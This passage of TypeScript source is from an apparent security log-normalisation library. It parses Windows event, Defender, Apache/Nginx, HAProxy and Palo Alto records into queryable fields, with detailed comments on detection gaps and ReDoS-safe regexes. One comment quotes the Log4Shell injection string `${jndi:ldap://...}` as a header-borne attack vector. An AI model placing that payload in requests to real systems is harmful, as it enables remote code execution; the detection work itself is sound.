    // A 5145 with no share and no access is the event without its content: what
    // makes it interesting is that the share was ADMIN$ and the access was a
    // WRITE. `Ransomware Network Propagation` is written on exactly those two
    // facts, and the threshold RECOUNT re-reads the message — so the rule
    // matched at ingest through the widened raw line and then failed to confirm.
    //
    // `Accesses:` is captured to the end of its clause rather than to the first
    // space: Windows writes `WriteData (or AddFile)`, and stopping at the space
    // keeps the half that does not say what happened.
    push("share", dataOrKv("ShareName") ?? line.match(/\bShare Name\s*:\s*([^\s,;]+)/i)?.[1]);
    push("relativeTarget", dataOrKv("RelativeTargetName") ?? line.match(/\bRelative Target Name\s*:\s*([^\s,;]+)/i)?.[1]);
    push("accessMask", dataOrKv("AccessMask"));
    push("accesses", line.match(/\bAccesses\s*:\s*([^\n]{1,60}?)\s*(?:\s{2,}|Access Reasons|Access Mask|Privileges|$)/i)?.[1]?.trim());
  }
  if (eid === "4657" || eid === "4663" || eid === "4656" || eid === "4660") {
    push("objectName", dataOrKv("ObjectName"));
    push("objectType", dataOrKv("ObjectType"));
    push("accessMask", dataOrKv("AccessMask"));
  }
  if (_WIN_TASK_EIDS.has(eid)) {
    push("taskName", taskName);
    // WHAT the task was created to run. `taskName` alone says a scheduled task
    // appeared; these two say whether it is an Office updater or a downloader.
    push("taskCommand", taskCommandCut);
    push("taskArgs", taskArgsCut);
  }
  if (eid === "4720" || eid === "4726" || eid === "4728" || eid === "4732" || eid === "4756") {
    push("targetAccount", dataOrKv("TargetUserName"));
    push("targetDomain", dataOrKv("TargetDomainName"));
  }
  // 4672 — WHICH privileges were assigned is the entire signal. Without it the
  // event is "an admin logged on", which happens thousands of times a day on every
  // DC, so any rule on it is pure noise; with it, SeDebugPrivilege / SeTcbPrivilege
  // separate a notable grant from routine administration. The list was being
  // dropped, which is why the shipped 4672 rule could only match the bare event id.
  if (eid === "4672") {
    // The list is multi-token ("SeDebugPrivilege SeTcbPrivilege …"), and dataOrKv
    // stops at the first whitespace, so take the whole run of Se*Privilege names.
    const privs = line.match(/<Data\s+Name=["']PrivilegeList["']>([^<]+)<\/Data>/i)?.[1]
      // Single bounded quantifier over one character class, then trimmed back to
      // the last complete token. The natural spelling —
      // `(?:Se[A-Za-z]+Privilege[\s,]*)+` — nests a quantifier inside a
      // quantifier, which is the catastrophic-backtracking shape the ReDoS
      // scanner flags, and this runs on the ingest hot path where the input is
      // attacker-influenced. Behaviour is unchanged for real 4672 records.
      ?? (() => {
        const run = line.match(/\bPrivileges?\s*[=:]?\s*(Se[A-Za-z\s,]{1,2000})/i)?.[1];
        if (!run) return undefined;
        const end = run.toLowerCase().lastIndexOf("privilege");
        return end >= 0 ? run.slice(0, end + "privilege".length) : undefined;
      })();
    push("privileges", privs?.trim().replace(/[\s,]+/g, ","));
  }
  // 4776 — the status code is the ONLY thing distinguishing a successful NTLM
  // validation (0x0, one of the highest-volume events a DC emits) from a failed
  // one (0xC000006A bad password, 0xC0000064 unknown user, 0xC0000234 locked out).
  // Dropping it made success and failure byte-identical after parsing, so no rule
  // could tell them apart.
  if (eid === "4776") {
    push("status", dataOrKv("Status") ?? dataOrKv("ErrorCode") ?? dataOrKv("Error Code"));
    push("logonAccount", dataOrKv("TargetUserName") ?? dataOrKv("Logon Account"));
  }
  // `bits` is a per-EventID whitelist, so an event with no handler above — or one
  // whose specialist declined — produced `[EventID 4104] PowerShell script block
  // logging` and nothing else: the deobfuscated script body, the USB device
  // string, the firewall profile name, all discarded. Detection survived only
  // because compileRule widens message positives to search the raw line too. Two
  // things do not survive it: the analyst reads `message` in the UI and in
  // search, and rule NEGATIONS read the parsed message alone — a not_contains
  // guard written against script content was inert against a message that never
  // contained any.
  //
  // So when the whitelist yielded nothing, carry the line's own tail instead of
  // an empty string. Bounded and cut at a safe boundary by the same helper the
  // service-image sweep uses, because this text is attacker-authored.
  let detail = bits.length ? ` | ${bits.join(" ")}` : "";
  if (!bits.length) {
    const after = line.replace(/^.*?\bEventID\s*[=:]?\s*\d{1,5}\s*/i, "").trim();
    const tail = after && after.length !== line.length ? after : "";
    const cut = tail ? _winSafeCut(tail, 300) : "";
    if (cut) detail = ` | ${cut}`;
  }
  const winTs = time && !isNaN(new Date(time).getTime()) ? new Date(time) : new Date();

  // ── Queryable Windows field surface ─────────────────────────────────────────
  // Everything above lands in `message` and nowhere else, so a rule had to regex
  // the rendered text — and that text is not stable across transports. The same
  // 4624 reads `[EventID 4624] Account successfully logged on — user=administrator
  // | logonType=10` here, `[Winlogbeat] EventId=4624 channel=Security …` from
  // parseWinlogbeat and something different again from the NXLog JSON path, so one
  // event produced different rule decisions depending on how it was shipped. The
  // sampled Security 4624 exposed no queryable eventId, provider, channel, domain,
  // sid or logonType at all, and the sampled 4688 no processName, parentProcess or
  // commandLine — the three fields every process-behaviour rule is written against.
  //
  // These are the key names the shared extractor (_extractDetectionFields) and
  // logNormalizer's alias map already use, so an XML-sourced event now keys
  // identically to a key=value one. eventId and logonType are NUMBERS there, and a
  // string here would make `eventId = 4624` match one transport and not the other.
  //
  // Every entry comes from a value the record actually carries: nothing is derived
  // from the event id or defaulted, and Windows' own "no value" placeholders are
  // treated as absent rather than stored — the same rule the IpPort=0 and user="-"
  // handling above already follow.
  const winFields: Record<string, string | number> = { eventId: Number(eid) };
  const putWin = (k: string, v: string | undefined, max = 500) => {
    const t = v?.trim();
    if (!t || t === "-") return;
    winFields[k] = t.slice(0, max);
  };
  // A Defender/WEF line names provider and channel in one token —
  // `Microsoft-Windows-Windows Defender/Operational` — and the provider half
  // contains a space, so it cannot be read with the bare-token pattern below.
  const providerChannel = line.match(/\b(Microsoft-Windows-[\w. -]{1,64})\/(Operational|Admin|Analytic|Debug)\b/i);
  putWin("provider", line.match(/<Provider\s+Name=["']([^"']{1,128})["']/i)?.[1]
    // Quoted form first: a provider name legitimately contains spaces
    // ("Service Control Manager"), and only the quotes say where it ends.
    ?? line.match(/\bProviderName\s*[=:]\s*"([^"]{1,128})"/i)?.[1]
    ?? line.match(/\bProviderName\s*[=:]\s*([^\s"',;]{1,128})/i)?.[1]
    ?? providerChannel?.[1]
    ?? line.match(/\b(Microsoft-Windows-Windows Defender)\b/i)?.[1]
    ?? line.match(/\b(Microsoft-Windows-[\w.-]{1,64})/i)?.[1], 128);
  putWin("channel", line.match(/<Channel>([^<]{1,128})<\/Channel>/i)?.[1]
    ?? line.match(/\b(?:Channel|Log\s?Name)\s*[=:]\s*["']?([^\s"',;]{1,128})/i)?.[1]
    ?? (providerChannel ? `${providerChannel[1]}/${providerChannel[2]}` : undefined), 128);
  // Defender writes its findings in the TEXT form as
  // `Threat Name: X  Severity: Y  Action: Z  Path: P`. The JSON shape of the
  // very same event (EventID 1116) gets threatName / vendorSeverity /
  // processName columns; the syslog shape got provider and channel and nothing
  // else. The malware FAMILY — the pivot for "where else did Wacatac land" — is
  // in the text either way, so no rule was dark; what breaks is a filter on
  // threatName, which returns the JSON-shipped hosts and silently omits the
  // syslog-shipped ones. A partial answer that looks complete.
  //
  // Scoped to Defender's own channel: `Action:`, `Path:` and `Severity:` are
  // far too generic to read off an arbitrary Windows event.
  if (/Windows Defender/i.test(`${winFields.provider ?? ""} ${winFields.channel ?? ""}`)) {
    // The event's own text says `Name: HackTool:Win32/Mimikatz.D` — "Threat
    // Name:" is how some forwarders relabel it. Both are read; `Process Name:`
    // is not the threat, hence the lookbehind.
    putWin("threatName", line.match(/\bThreat\s+Name:\s*(\S{1,128})/i)?.[1]
      ?? line.match(/(?<!Process )(?<!\w)Name:\s*(\S{1,128})/)?.[1], 128);
    putWin("vendorSeverity", line.match(/\bSeverity:\s*(\S{1,32})/i)?.[1], 32);
    putWin("outcome", line.match(/\bAction:\s*(\S{1,32})/i)?.[1], 32);
    // Defender prefixes the resource kind: `file:_C:\Users\…`.
    putWin("filePath", line.match(/\bPath:\s*(?:file:_|containerfile:_)?(\S{1,400})/i)?.[1], 400);
    putWin("detectionSource", line.match(/\bDetection\s+Source:\s*(\S{1,64})/i)?.[1], 64);
  }
  putWin("targetUser", dataOrKv("TargetUserName"), 128);
  putWin("subjectUser", dataOrKv("SubjectUserName"), 128);
  putWin("domain", dataOrKv("TargetDomainName") ?? dataOrKv("SubjectDomainName"), 128);
  // S-1-0-0 is the NULL SID — Windows' literal spelling of "no principal here",
  // written into the Subject block of every network logon. The sampled 4624
  // carries exactly that, and storing it would give every anonymous logon in the
  // estate one shared identity to group and pivot on.
  const sid = dataOrKv("TargetUserSid") ?? dataOrKv("SubjectUserSid");
  if (sid !== "S-1-0-0") putWin("sid", sid, 64);
  const logonTypeRaw = dataOrKv("LogonType");
  if (logonTypeRaw && /^\d{1,2}$/.test(logonTypeRaw)) winFields.logonType = Number(logonTypeRaw);
  putWin("processName", newProcess, 300);
  // NOT `parentProcess` above: that one falls back to ParentProcessId, and a hex
  // PID filed under a name-keyed field becomes `process.parent.name = 0x1a2c` once
  // normalized — a value no rule can mean. Only the NAME is promoted here.
  putWin("parentProcess", xmlData(/<Data\s+Name=["'](?:ParentProcessName|ParentImage)["']\s*>([^<]*)<\/Data>/i)
    ?? line.match(/\b(?:ParentProcessName|ParentImage)(?:\s*[=:]\s*|\s+)([^\s,;<>]+)/i)?.[1], 300);
  putWin("commandLine", cmdLine, 500);
  putWin("serviceName", svcName, 128);
  putWin("serviceFileName", svcImageCut, 500);
  // The binPath IS the command line the SCM will execute, so it also belongs in
  // the field the process-behaviour rules read: `commandLine` is the key
  // logNormalizer maps onto the stored `CommandLine` alias, which is what every
  // LOLBin / encoded-PowerShell condition is written against. Guarded so a
  // record that carries a real CommandLine keeps it — 7045 and 4697 have no
  // CommandLine of their own for this to displace.
  if (!winFields.commandLine) putWin("commandLine", svcImageCut, 500);
  // Same treatment for the scheduled-task half of Windows persistence. The
  // task's action is a command line the scheduler will execute, so it belongs
  // in the key every LOLBin / encoded-PowerShell condition is written against;
  // `taskName` is the grouping entity (which task), and the two action fields
  // are the evidence (what it runs). The two action fields arrive already cut
  // on a safe boundary and `taskName` is bounded by its own readers, so
  // putWin's blind slice never fires on any of them.
  // Hyper-V names the machine it acted on and nothing else does. The generic
  // Windows path wins dispatch over the Hyper-V-specific parser for text and
  // XML input, and it dropped VirtualMachineName entirely — so an Export of
  // `dc01` (a full offline copy of a domain controller's disks, and with it
  // every credential in the domain) arrived with the VM named only inside the
  // free-text message, where no rule and no pivot can reach it.
  putWin("vmName", dataOrKv("VirtualMachineName") ?? dataOrKv("VmName"), 128);
  putWin("taskName", taskName, 260);
  putWin("taskCommand", taskCommandCut, 300);
  putWin("taskArguments", taskArgsCut, 300);
  if (!winFields.commandLine) putWin("commandLine", taskRunCut, 500);

  // Several Event IDs are owned by a SPECIALIST parser further down the file that
  // extracts fields this generic path does not — PowerShell's ScriptBlockText, the
  // LSASS GrantedAccess mask, the 4662 property GUID. Dispatch is source-ordered and
  // this parser sits near the top, so for text/XML input those specialists were
  // structurally unreachable: every 4104 arrived as a flat info-level
  // "Windows Event 4104" with the deobfuscated script body discarded, and a DCSync
  // 4662 arrived with the replication GUID gone. Offer the line to the specialist
  // first and fall through when it declines, backfilling the envelope fields it does
  // not itself parse (it would otherwise stamp new Date() over the real event time).
  const specialist = WIN_SPECIALIST[eid];
  if (specialist) {
    const sp = specialist(line);
    if (sp) {
      return {
        ...sp,
        timestamp: time ? winTs : sp.timestamp,
        sourceIp: sp.sourceIp ?? srcIp,
        port: sp.port ?? (ipPort && ipPort !== "0" ? safePort(ipPort) : undefined),
        // IpPort is the CLIENT's port of a network logon: say so, or the document
        // files it as destination.port (the specialist's own port keeps its side).
        ...(sp.port == null && ipPort && ipPort !== "0" ? { portIs: "source" as const } : {}),
        hostname: sp.hostname ?? computer,
        user: sp.user ?? user,
        action: sp.action ?? action,
        // Same backfill rule as the envelope fields above, per key: a 4104 or a
        // DCSync 4662 is no less in need of a queryable eventId/provider/channel
        // than any other Windows event, and neither specialist extracts them.
        // Anything the specialist DOES set wins.
        fields: sp.fields ? { ...winFields, ...sp.fields } : winFields,
      };
    }
  }

  // A Defender detection's message names WHAT was detected and where. It was
  // the event's generic description, so a rule or search for the family name
  // found the JSON-shipped hosts and none of the text-shipped ones.
  const defenderFinding = winFields.threatName
    ? ` ${winFields.threatName}${winFields.filePath ? ` at ${String(winFields.filePath).slice(0, 200)}` : ""}${winFields.vendorSeverity ? ` severity=${winFields.vendorSeverity}` : ""}`
    : "";
  const winMessage = `[EventID ${eid}] ${subject}${defenderFinding}${processContext}${detail}`;
  // parseLogLine's post-parse sweep reads `message`, which now carries the
  // binPath — but only the first 500 safe-cut characters of it. Sweep the value
  // itself as well so a URL sitting past that cut still surfaces as an
  // indicator. Bounded at 4096 and cut at a non-URL/non-hash character for the
  // same two reasons as the display copy: this text is attacker-authored, and a
  // truncated `url:` entry would be a fabricated indicator. `iocs` staying
  // undefined when nothing is found leaves parseLogLine's own sweep to run,
  // exactly as before.
  const svcSweep = svcImage ? _winSafeCut(svcImage, _WIN_SWEEP_MAX) : undefined;
  // The scheduled-task action gets the same treatment as the service binPath:
  // `message` carries only the 300-character display cut of each half, so a URL
  // sitting past it would otherwise never be seen. Only the <Command> and
  // <Arguments> values are in here — never the task XML around them — for the
  // namespace reason given at the extraction above.
  const taskSweep = taskActions.length ? _winSafeCut(taskActions.join(" "), _WIN_SWEEP_MAX) : undefined;
  const extraSweep = [svcSweep, taskSweep].filter(Boolean).join(" ");
  const winIocs = extraSweep ? _extractIOCsFromMessage(`${winMessage} ${extraSweep}`) : undefined;

  return {
    timestamp: winTs,
    // Same as the 33 sites above: the machine name was preferred over the
    // product, so every endpoint became its own `source`. The `|| "windows"`
    // fallback already said what belongs here; the host stays in `hostname`.
    source: "windows",
    level: evt.level,
    category: evt.category,
    message: winMessage,
    sourceIp: safeIp(srcIp),
    port: ipPort && ipPort !== "0" ? safePort(ipPort) : undefined,
    ...(ipPort && ipPort !== "0" ? { portIs: "source" as const } : {}),
    action,
    user: safeUser(user),
    hostname: computer,
    iocs: winIocs,
    fields: winFields,
    rawLine: line,
    parserUsed: "windows",
  };
}

// ══════════════════════════════════════════════════════════════════════════════

// ══════════════════════════════════════════════════════════════════════════════
// 9. Apache/Nginx Combined Log Format
// ══════════════════════════════════════════════════════════════════════════════

export function parseWebAccessLog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // The response-size field is "-" whenever no body was sent — HEAD requests, 304
  // Not Modified, 204 No Content, and any aborted request. Requiring \d+ meant
  // those lines were not recognised as web logs at all and fell through to the raw
  // parser, so `HEAD /admin` probes and 304-heavy traffic were invisible to every
  // web rule. The CLF spec allows "-" here.
  // The trailing `"referrer" "user-agent"` pair of the COMBINED format is now
  // captured. It was not, and the cost was severe: the normalized message was
  // `GET /api/user 200 1234` and rule conditions read log.message with no access
  // to the raw line, so every header-borne attack was invisible to every rule.
  // That includes Log4Shell — `${jndi:ldap://...}` in the User-Agent is THE
  // canonical exploitation vector — along with exploit-kit, scanner and
  // malicious-UA detection. URL-borne attacks still worked, which is why this
  // went unnoticed: the half of web attack surface that lives in the path was
  // covered and the half that lives in the headers was not.
  //
  // The group is OPTIONAL so the COMMON format (no referrer/UA) still parses
  // exactly as before.
  const m = line.match(/^(\S+)\s+\S+\s+(\S+)\s+\[([^\]]+)\]\s+"(\S+)\s+(\S+)\s+\S+"\s+(\d+)\s+(\d+|-)(?:\s+"([^"]*)"\s+"([^"]*)")?/);
  if (!m) return null;

  const status = parseInt(m[6]);
  const referrer = m[8] && m[8] !== "-" ? m[8] : undefined;
  const userAgent = m[9] && m[9] !== "-" ? m[9] : undefined;

  // Carried UNCONDITIONALLY when present, not "only when it looks suspicious".
  // A parser that decides which requests deserve their headers recorded has made
  // the detection decision itself, and every rule is then limited to what the
  // parser already suspected. Capped instead: these are the highest-volume logs
  // in most estates, and an unbounded header would let one request dominate a
  // batch. 300 chars comfortably holds a real UA and any injected payload's
  // recognisable head.
  const uaPart = userAgent ? ` ua="${userAgent.slice(0, 300)}"` : "";
  const refPart = referrer ? ` ref="${referrer.slice(0, 200)}"` : "";

  return {
    timestamp: vendorTime(m[3].replace(/\//g, " ").replace(":", " ")),
    source: "webserver",
    level: status >= 500 ? "error" : status >= 400 ? "warn" : "info",
    // A web request is a WEB event whatever it answered. This read
    // `status === 401 || status === 403 ? "authentication" : "web"`, with no
    // comment, and it rewrote the event's KIND from its OUTCOME — the one thing
    // tests/an-event-says-what-kind-it-is-and-says-it-once.test.ts exists to
    // stop. The cost was not cosmetic: `category` becomes ECS
    // `event.category`, the OCSF classifier takes authentication (P6) ahead of
    // HTTP (P9), and so an nginx `GET /admin/config.php 403` exported as an
    // OCSF Authentication event with NO url, NO http_request and NO
    // http_response — the request itself, which is the whole evidence of
    // forced browsing, dropped from the export
    // (tests/universal-normalization.test.ts section 6). It also put every
    // 401/403 into the authentication facet, so a scanner walking an estate's
    // admin paths read as an authentication-failure spike.
    //
    // 403 is not an authentication attempt at all — it is authorization
    // refusing an already-identified caller — and a 401 is a challenge, not a
    // credential failure. The status is not lost: it is on `level` (warn), in
    // the message, and typed in the ECS tree as http.response.status_code,
    // which is where a rule about 401/403 should read it.
    category: "web",
    message: `${m[4]} ${m[5]} ${status} ${m[7]}${refPart}${uaPart}`,
    sourceIp: safeIp(m[1]),
    user: safeUser(m[2] !== "-" ? m[2] : undefined),
    port: 80,
    protocol: "http",
    // NOTE: `action` is the HTTP METHOD here by DELIBERATE contract —
    // parser-completeness.test.ts asserts it ("Apache combined log: action → POST").
    // That carries the same weakness fixed in Squid (the field a rule keys on holds
    // no verdict), but Squid had no such contract and Apache does, and the parser
    // audit did not raise it. Changing a tested contract on a hunch is not this
    // round's business; the status class is available on `level` and in the message.
    action: m[4],
    rawLine: line,
    parserUsed: "webaccess",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 10. HAProxy HTTP log
// ══════════════════════════════════════════════════════════════════════════════

/**
 * EVERY QUANTIFIER IS BOUNDED, and that is the whole point of this constant.
 *
 * The unbounded form — `(\S+):(\d+)\s+\[([^\]]+)\]\s+(\S+)\s+(\S+)\s+…` — is
 * quadratic on any line that does not contain the shape. `\S+` consumes to the
 * end of a run, backtracks the whole way looking for `:<digits>`, fails, and
 * the engine repeats that from the NEXT start position: O(n·run). Measured by
 * driving all 3,915 parser functions over hostile input, this was the single
 * worst parser in the library and the ONLY one that took more than 1ms on one
 * line (median parser: 0.002ms): 44ms of the 113ms that all 3,915 spend on a
 * 14KB line, 39% of the total, against 0.0ms for a real HAProxy record.
 *
 * It is reachable in production. `_MAX_PARSE_BYTES` truncates at 16384 and
 * the long-run guard routes a 2048-character run of non-whitespace to raw
 * normalization, but a 14KB line of 2000-character runs separated by single
 * spaces passes BOTH and is not exotic — a stack trace, a long SQL statement,
 * a base64 blob with spaces. Through the dispatcher that line cost 133ms
 * against 0.1ms for a realistic one.
 *
 * CORRECTION. 2.1393.0 stated that figure as 374ms. That number was measured
 * with the warm-up run on a SHORT line only, so the first long-line parse paid
 * for JIT compilation of the long-line path and the reading was inflated
 * roughly threefold. Re-measured against a worktree at the pre-fix commit with
 * the warm-up on each shape being measured, the honest steady-state cost of
 * that line was 133ms, of which this pattern was ~43ms. The direction and the
 * fix are unchanged; the headline was overstated.
 *
 * The bounds are the format's own, from HAProxy's log documentation: an
 * address is at most 45 characters even as IPv6-with-zone (64 here for a unix
 * socket path), a port is 5 digits, the bracketed accept date is 64, frontend
 * and backend/server names are capped by HAProxy's own identifier limits, the
 * five timers are milliseconds and the byte count fits a 64-bit integer. Every
 * real record matches as it did before; a line without the shape now fails in
 * linear time. This is the same fix, for the same reason, that bounds the DNS
 * label group in server/logNormalizer.ts to 127 labels rather than `+`.
 */
const _HAPROXY_RE =
  /([^\s]{1,64}):(\d{1,5})\s+\[([^\]]{1,64})\]\s+(\S{1,128})\s+(\S{1,128})\s+(\d{1,10})\/(\d{1,10})\/(\d{1,10})\/(\d{1,10})\/(\d{1,10})\s+(\d{1,5})\s+(\d{1,20})/;
/** The method out of the trailing quoted request. Bounded for the same reason. */
const _HAPROXY_METHOD_RE = /"([A-Z]{1,10})\s+\S{1,512}/;

export function parseHAProxyLog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  const m = _HAPROXY_RE.exec(line);
  if (!m) return null;

  // m[3] is HAProxy's bracketed timestamp ("03/Jun/2026:15:30:00.123") which
  // new Date() can't parse directly — fall back to extractTimestamp which
  // also picks up the leading syslog timestamp on the line.
  const status = parseInt(m[11]);
  // The trailing quoted request ("GET /path HTTP/1.1") carries the HTTP
  // method; the status class is the outcome when the request is absent
  // (<BADREQ> truncation).
  const method = _HAPROXY_METHOD_RE.exec(line)?.[1];
  return {
    timestamp: vendorTime(extractTimestamp(line)),
    source: "haproxy",
    level: status >= 500 ? "error" : status >= 400 ? "warn" : "info",
    category: "web",
    message: line,
    sourceIp: safeIp(m[1]),
    port: safePort(m[2]),
    action: method ?? (Number.isFinite(status) ? (status >= 400 ? "denied" : "allowed") : undefined),
    rawLine: line,
    parserUsed: "haproxy",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 12. Palo Alto PAN-OS (CSV syslog format)
// ══════════════════════════════════════════════════════════════════════════════

// Record types this parser claims (column 3 of the PAN-OS CSV). A firewall or
// Panorama forwarding its FULL log set (syslog or an HTTP server profile
// pointed at the HEC receiver) emits far more than the TRAFFIC/THREAT/SYSTEM
// trio — CONFIG audit trails, decryption/tunnel telemetry, HIP posture
// matches, authentication events, correlated-threat records, IP-tag updates.
// Those all previously fell through to the generic syslog/raw parsers, losing
// every column. GLOBALPROTECT and USERID/AUTH are deliberately ABSENT: they
// have dedicated parsers later in the dispatch chain (parseGlobalProtect,
// parsePaloAltoAuth) that already claim and extract those records.
const _PAN_TYPE_RE = /,(?:TRAFFIC|THREAT|SYSTEM|CONFIG|HIP-?MATCH|DECRYPTION|TUNNEL|AUTHENTICATION|CORRELATION|IPTAG|USERID|GTP|SCTP),/;

/** Quote-aware PAN-OS CSV split. PAN-OS wraps a field containing commas in
 *  double quotes ("Apache Log4j, RCE") and doubles embedded quotes (""). The
 *  naive split(",") this parser used shifted every column after the first
 *  quoted-comma field — on a THREAT record that puts the port/protocol/action
 *  reads in the wrong columns. Quotes are honoured only at field START, so a
 *  stray mid-value quote stays literal; behaves exactly like split(",") on
 *  lines without a double quote. */
export function _panCsvSplit(line: string): string[] {
  if (!line.includes('"')) return line.split(",");
  const out: string[] = [];
  let cur = "", inQ = false;
  for (let i = 0; i < line.length; i++) {
    const ch = line[i];
    if (inQ) {
      if (ch === '"') {
        if (line[i + 1] === '"') { cur += '"'; i++; }
        else inQ = false;
      } else cur += ch;
    } else if (ch === '"' && cur === "") {
      inQ = true;
    } else if (ch === ",") {
      out.push(cur); cur = "";
    } else cur += ch;
  }
  out.push(cur);
  return out;
}

export function parsePaloAlto(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // PAN-OS CSV: FUTURE_USE,receive_time,serial,type,subtype,...
  if (!_PAN_TYPE_RE.test(line)) return null;

  const fields = _panCsvSplit(line);
  // The type token must actually sit in its CSV column — a line that merely
  // CONTAINS ",TRAFFIC," inside some other field is not a PAN-OS record. (A
  // leading syslog header without commas folds into fields[0] and leaves every
  // index intact, so relayed lines still line up.)
  const logType = fields[3] ?? "";
  if (!/^(?:TRAFFIC|THREAT|SYSTEM|CONFIG|HIPMATCH|HIP-MATCH|DECRYPTION|TUNNEL|AUTHENTICATION|CORRELATION|IPTAG|USERID|GTP|SCTP)$/.test(logType)) return null;
  const subType = fields[4] ?? "";

  // Panorama-relayed short/CONFIG records belong to parsePanorama (#103 in the
  // dispatch chain), which reads Panorama's own column layout. Claiming them
  // here would steal its lines and degrade their extraction.
  const panorama = /panorama/i.test(line);
  if (panorama && (logType === "CONFIG" || fields.length < 31)) return null;

  // The newer record types are claimed only when the line also carries PAN-OS's
  // distinctive "YYYY/MM/DD HH:MM:SS" timestamp in the receive_time or
  // generated_time column — a 4th CSV column reading "CONFIG" or "TUNNEL" is
  // not, by itself, evidence of a PAN-OS record the way ",TRAFFIC," + 31
  // columns is. (TRAFFIC/THREAT/SYSTEM keep their original, looser claim.)
  const legacyType = logType === "TRAFFIC" || logType === "THREAT" || logType === "SYSTEM";
  const panTime = [fields[1], fields[6]].some((t) => !!t && /^\d{4}\/\d{2}\/\d{2} \d{2}:\d{2}:\d{2}/.test(t.trim()));
  if (!legacyType && !panTime) return null;

  // receive_time (col 1), generated_time (col 6) fallback — both are the
  // "YYYY/MM/DD HH:MM:SS" PAN-OS shape. A relayed line whose col 1 is not a
  // date falls back to the syslog-header/ISO scan so the event keeps its own
  // time instead of ingest time.
  let timestamp: Date | null = null;
  for (const t of [fields[1], fields[6]]) {
    if (t && /^\d{4}\/\d{2}\/\d{2}/.test(t.trim())) {
      const d = vendorTime(t);
      if (!isNaN(d.getTime())) { timestamp = d; break; }
    }
  }
  timestamp ??= vendorTime(extractTimestamp(line));

  // THREAT/TRAFFIC columns past the ones already read positionally below. Each
  // is VALIDATED before it is used rather than trusted by index alone: if a
  // firmware revision shifts the layout, the field is omitted instead of being
  // labelled as something it is not. `severity` must be one of PAN-OS's own
  // five words; `threatid` must not be a bare number (that would be a port or
  // a count from a shifted column).
  // `misc` was the one of the three that trusted its index, and it shows: on the
  // corpus it delivered `8452`, `60`, `0` and the literal word `desc` into
  // `fields.requestUrl` and into the message as `uri=`. Column 31 is `misc` on
  // THREAT/WILDFIRE but a byte or packet count on TRAFFIC, which is exactly the
  // shifted-layout case the note above describes — so validate it the same way.
  // PAN-OS puts either a URL (host+path, with or without a scheme) or a file
  // name here; neither is ever a bare integer, and both carry a `.` or a `/`.
  const panMiscRaw = fields[31]?.trim() || "";
  const panMiscLooksReal = !!panMiscRaw && !/^\d+$/.test(panMiscRaw) && /[./]/.test(panMiscRaw);
  // A URL and a file name are different columns downstream. `misc` on a URL
  // filtering or THREAT record is a path; on a WILDFIRE verdict it is the file
  // that was submitted, and `invoice.exe` is not a URL that was requested.
  const panMiscIsUrl = panMiscLooksReal && (panMiscRaw.includes("/") || /^https?:/i.test(panMiscRaw));
  const panMisc = panMiscLooksReal ? panMiscRaw : "";
  const panMiscFile = panMiscLooksReal && !panMiscIsUrl ? panMiscRaw : "";
  const panThreatRaw = fields[32]?.trim() || "";
  const panThreat = panThreatRaw && !/^\d+$/.test(panThreatRaw) ? panThreatRaw : "";
  const panSevRaw = fields[34]?.trim().toLowerCase() || "";
  const panSev = /^(?:critical|high|medium|low|informational)$/.test(panSevRaw) ? panSevRaw : "";

  const panTrafficBits = logType === "TRAFFIC" && fields.length >= 34 ? [
    /^\d{1,5}$/.test(fields[25]?.trim() ?? "") ? `dport=${fields[25].trim()}` : "",
    /^[a-z0-9][a-z0-9._-]{0,63}$/i.test(fields[14]?.trim() ?? "") ? `app=${fields[14].trim()}` : "",
    /^\d+$/.test(fields[32]?.trim() ?? "") ? `bytes_sent=${fields[32].trim()}` : "",
    /^\d+$/.test(fields[33]?.trim() ?? "") ? `bytes_received=${fields[33].trim()}` : "",
  ].filter(Boolean) : [];

  const base = {
    timestamp,
    source: "paloalto",
    // The message was `PAN-OS TYPE/SUBTYPE: ` plus the LAST CSV field. Real
    // PAN-OS records end in a run of empty padding columns, so that field is
    // the empty string and the message stopped at the colon: a critical Apache
    // Struts OGNL injection, reset by the firewall, said only "PAN-OS
    // THREAT/vulnerability:" while the threat name, the severity, the URI and
    // the verdict all sat unread in the same line.
    message: [`PAN-OS ${logType}/${subType}:`,
              panThreat, panSev ? `severity=${panSev}` : "",
              panMisc ? `uri=${panMisc}` : "",
              fields[30]?.trim() ? `action=${fields[30].trim()}` : "",
              fields[7]?.trim() && fields[8]?.trim() ? `${fields[7].trim()} → ${fields[8].trim()}` : "",
              // A TRAFFIC record's substance is WHAT left and HOW MUCH: the
              // destination port, the App-ID and the byte counters. They were
              // read into `fields` below and never reached the message, and
              // detection rules read the message — so a 6 GB upload to an
              // unknown host and a Tor session on 9001 rendered identically to
              // a page load, and "Large Outbound Data Transfer" and "Tor Exit
              // Node Communication" could never fire on a Palo Alto firewall.
              // Each value is validated as the `fields` reads below are.
              ...panTrafficBits,
              // Fall back to the old behaviour only when nothing above matched,
              // so a record in a layout this does not recognise is no worse off.
              (panThreat || panSev || panMisc || panTrafficBits.length) ? "" : (fields[fields.length - 1] || "")]
             .filter(Boolean).join(" "),
    // fields[2] is the SERIAL NUMBER, and it was going into `hostname` — so a
    // search for the firewall by the name it is known by (`pa-fw1`, right there
    // in the syslog header) returned nothing, and the hostname column held a
    // twelve-digit number. The header name wins; the serial keeps its own field.
    // The `<PRI>` was REQUIRED here, and PAN-OS syslog very often arrives
    // without one — a file-based collection, or a relay that strips it. On such
    // a line the header name could not be read and this fell through to
    // fields[2], the twelve-digit DEVICE SERIAL, which is what nine corpus
    // records carry as their hostname: `013201001234` where the header says
    // `PA-3220`. The note above already states the intent — "The header name
    // wins; the serial keeps its own field" — and it only held when a PRI
    // happened to be present. Make the PRI optional so the intent is the
    // behaviour.
    // …and the serial is not accepted as a stand-in when the header cannot be
    // read at all. A syslog sub-dispatch hands this parser the message BODY for
    // three of the corpus records, so there is no header here to match — and the
    // fallback then supplied `013201001234` anyway, which is the one value the
    // note above says must NOT end up in this column. A bare run of digits is
    // never a host name; leaving it empty lets parseLogLine fill it from the
    // header it still has, and `deviceSerial` keeps the number either way.
    hostname: line.match(/^(?:<\d{1,3}>)?\s*(?:\w{3}\s+\d{1,2}\s+\d{2}:\d{2}:\d{2}|\d{4}-\d{2}-\d{2}T[\d:.]{8,18}\S*)\s+([A-Za-z0-9][A-Za-z0-9._-]{0,63})\s/)?.[1]
